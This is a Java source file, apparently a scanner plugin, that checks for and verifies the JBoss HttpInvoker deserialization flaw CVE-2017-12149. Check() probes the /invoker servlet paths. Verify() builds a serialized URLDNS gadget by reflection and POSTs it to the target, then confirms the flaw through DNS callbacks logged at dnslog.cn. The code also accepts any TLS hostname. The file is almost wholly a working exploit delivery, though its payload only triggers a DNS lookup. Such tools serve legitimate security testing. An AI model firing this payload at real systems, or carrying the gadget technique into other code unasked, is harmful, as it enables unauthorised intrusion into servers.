import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.HashMap;
import java.util.concurrent.TimeUnit;
import javax.net.ssl.HostnameVerifier;
import javax.net.ssl.SSLSession;
import okhttp3.MediaType;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.RequestBody;
import okhttp3.Response;

public class CVE_2017_12149 {
    private String name = "\u53cd\u5e8f\u5217\u5316\u6f0f\u6d1e CVE-2017-12149";
    private String descript = "JBoss\u7684HttpInvoker\u7ec4\u4ef6\u7684doFilter\u65b9\u6cd5\u5728\u6ca1\u6709\u8fdb\u884c\u4efb\u4f55\u5b89\u5168\u68c0\u67e5\u548c\u9650\u5236\u7684\u60c5\u51b5\u4e0b\u5c1d\u8bd5\u5c06\u6765\u81ea\u5ba2\u6237\u7aef\u7684\u5e8f\u5217\u5316\u6570\u636e\u6d41\u8fdb\u884c\u53cd\u5e8f\u5217\u5316,\u8be5POC\u53ea\u80fd\u7b80\u5355\u5224\u65ad\uff0c\u68c0\u6d4b\u9700\u8981\u8fdb\u4e00\u6b65\u786e\u8ba4";
    private String code = "CVE-2017-12149";
    HostnameVerifier hostnameVerifier = new HostnameVerifier(){

        @Override
        public boolean verify(String hostname, SSLSession session) {
            return true;
        }
    };
    private final OkHttpClient okHttpClient = new OkHttpClient.Builder().connectTimeout(120L, TimeUnit.SECONDS).readTimeout(120L, TimeUnit.SECONDS).hostnameVerifier(this.hostnameVerifier).writeTimeout(120L, TimeUnit.SECONDS).build();

    public String Check(String target) throws IOException {
        String[] payloadList = new String[]{"/invoker/EJBInvokerServlet", "/invoker/JMXInvokerServlet", "/invoker/readonly/JMXInvokerServlet", "/invoker/restricted/JMXInvokerServlet"};
        URL targetUrl = new URL(target);
        Request.Builder builder = new Request.Builder();
        try {
            for (String payloadUrl : payloadList) {
                payloadUrl = targetUrl.getProtocol() + "://" + targetUrl.getHost() + ":" + targetUrl.getPort() + payloadUrl;
                Request request = builder.get().url(payloadUrl).build();
                Response response = this.okHttpClient.newCall(request).execute();
                if (response.code() != 500) continue;
                return "\u5b58\u5728" + this.name + "\uff0c\u9700\u8fdb\u4e00\u6b65Check";
            }
            return "\u672a\u53d1\u73b0" + this.name;
        }
        catch (IOException e) {
            System.out.println(e.toString());
            return "Url \u8bf7\u6c42\u5931\u8d25\uff0c\u672a\u53d1\u73b0 " + this.name;
        }
    }

    public String Verify(String target, String callbackDomain) throws Exception {
        String cookie = null;
        String domain = callbackDomain == null ? "" : callbackDomain.trim();
        boolean auto = false;
        if (domain.isEmpty()) {
            HttpURLConnection conn = (HttpURLConnection)new URL("http://www.dnslog.cn/getdomain.php").openConnection();
            conn.setConnectTimeout(5000);
            conn.setReadTimeout(5000);
            conn.setRequestProperty("User-Agent", "Mozilla/5.0");
            if (conn.getResponseCode() == 200) {
                String setCookie = conn.getHeaderField("Set-Cookie");
                if (setCookie != null && setCookie.contains("PHPSESSID=")) {
                    int i = setCookie.indexOf("PHPSESSID=");
                    int j = setCookie.indexOf(59, i);
                    cookie = setCookie.substring(i, j < 0 ? setCookie.length() : j);
                }
                domain = CVE_2017_12149.readBody(conn.getInputStream()).trim();
                auto = true;
            }
        }
        if (domain.isEmpty()) {
            return "\u672a\u786e\u8ba4\uff1a\u65e0\u6cd5\u8fde\u63a5 dnslog.cn\uff0c\u8bf7\u5728\u201c\u56de\u8fde\u57df\u540d\u201d\u586b\u5165\u81ea\u5df1\u7684 DNSLog \u4e3b\u57df\u540e\u91cd\u8bd5";
        }
        String token = "art" + Long.toHexString(System.nanoTime());
        String oobUrl = "http://" + token + "." + domain + "/";
        byte[] payload = CVE_2017_12149.buildUrlDnsPayload(oobUrl);
        String base = target.endsWith("/") ? target.substring(0, target.length() - 1) : target;
        MediaType mediaType = MediaType.parse("application/x-java-serialized-object");
        OkHttpClient client = new OkHttpClient.Builder().connectTimeout(8L, TimeUnit.SECONDS).readTimeout(10L, TimeUnit.SECONDS).hostnameVerifier(this.hostnameVerifier).build();
        int lastCode = -1;
        boolean sent = false;
        for (String path : new String[]{"/invoker/EJBInvokerServlet", "/invoker/JMXInvokerServlet"}) {
            Request request = new Request.Builder().url(base + path).post(RequestBody.create(mediaType, payload)).build();
            try {
                Response response = client.newCall(request).execute();
                lastCode = response.code();
                if (lastCode != 404 && lastCode != 403) {
                    sent = true;
                    break;
                }
            }
            catch (IOException e) {
                System.out.println(e.toString());
            }
        }
        if (!sent) {
            return "\u672a\u786e\u8ba4\uff1ainvoker \u63a5\u53e3\u4e0d\u53ef\u8fbe\uff08HTTP " + lastCode + "\uff09\uff0c\u672a\u53d1\u9001 URLDNS";
        }
        if (auto) {
            for (int i = 0; i < 15; ++i) {
                Thread.sleep(1000L);
                String records = CVE_2017_12149.dnslogRecords(cookie);
                if (records == null || !records.contains(token)) continue;
                return "\u5df2\u9a8c\u8bc1\uff1a\u76ee\u6807\u89e6\u53d1 URLDNS \u56de\u8fde " + token + "." + domain + "\uff0c\u5b58\u5728 JBoss \u53cd\u5e8f\u5217\u5316\u6f0f\u6d1e";
            }
            return "\u672a\u786e\u8ba4\uff1a\u5df2\u5411 invoker \u53d1\u9001 URLDNS\uff08HTTP " + lastCode + "\uff09\uff0c15 \u79d2\u5185 DNSLog \u672a\u6536\u5230\u8bb0\u5f55\uff08\u76ee\u6807\u53ef\u80fd\u4e0d\u80fd\u51fa\u7f51\u6216\u6f0f\u6d1e\u5df2\u4fee\u590d\uff09";
        }
        return "OOB\u5df2\u53d1\u9001\uff1a\u8bf7\u5230 DNSLog \u5e73\u53f0\u786e\u8ba4\u662f\u5426\u51fa\u73b0\u8bb0\u5f55 " + token + "." + domain + "\uff08HTTP " + lastCode + "\uff09";
    }

    private static byte[] buildUrlDnsPayload(String url) throws Exception {
        URL u = new URL(url);
        Field field = URL.class.getDeclaredField("hashCode");
        field.setAccessible(true);
        field.set(u, 0);
        HashMap<URL, String> map = new HashMap<URL, String>();
        map.put(u, url);
        field.set(u, -1);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(bos);
        oos.writeObject(map);
        oos.flush();
        oos.close();
        return bos.toByteArray();
    }

    private static String dnslogRecords(String cookie) {
        try {
            HttpURLConnection conn = (HttpURLConnection)new URL("http://www.dnslog.cn/getrecords.php").openConnection();
            conn.setConnectTimeout(5000);
            conn.setReadTimeout(5000);
            conn.setRequestProperty("User-Agent", "Mozilla/5.0");
            if (cookie != null) {
                conn.setRequestProperty("Cookie", cookie);
            }
            if (conn.getResponseCode() == 200) {
                return CVE_2017_12149.readBody(conn.getInputStream());
            }
        }
        catch (Exception exception) {
            // empty catch block
        }
        return null;
    }

    private static String readBody(InputStream in) throws IOException {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        byte[] buf = new byte[1024];
        int n;
        while ((n = in.read(buf)) != -1) {
            bos.write(buf, 0, n);
        }
        return new String(bos.toByteArray(), "UTF-8");
    }

    public static void main(String[] args) throws IOException {
        CVE_2017_12149 c = new CVE_2017_12149();
        System.out.println(c.Check("http://127.0.0.1:7001/"));
    }
}
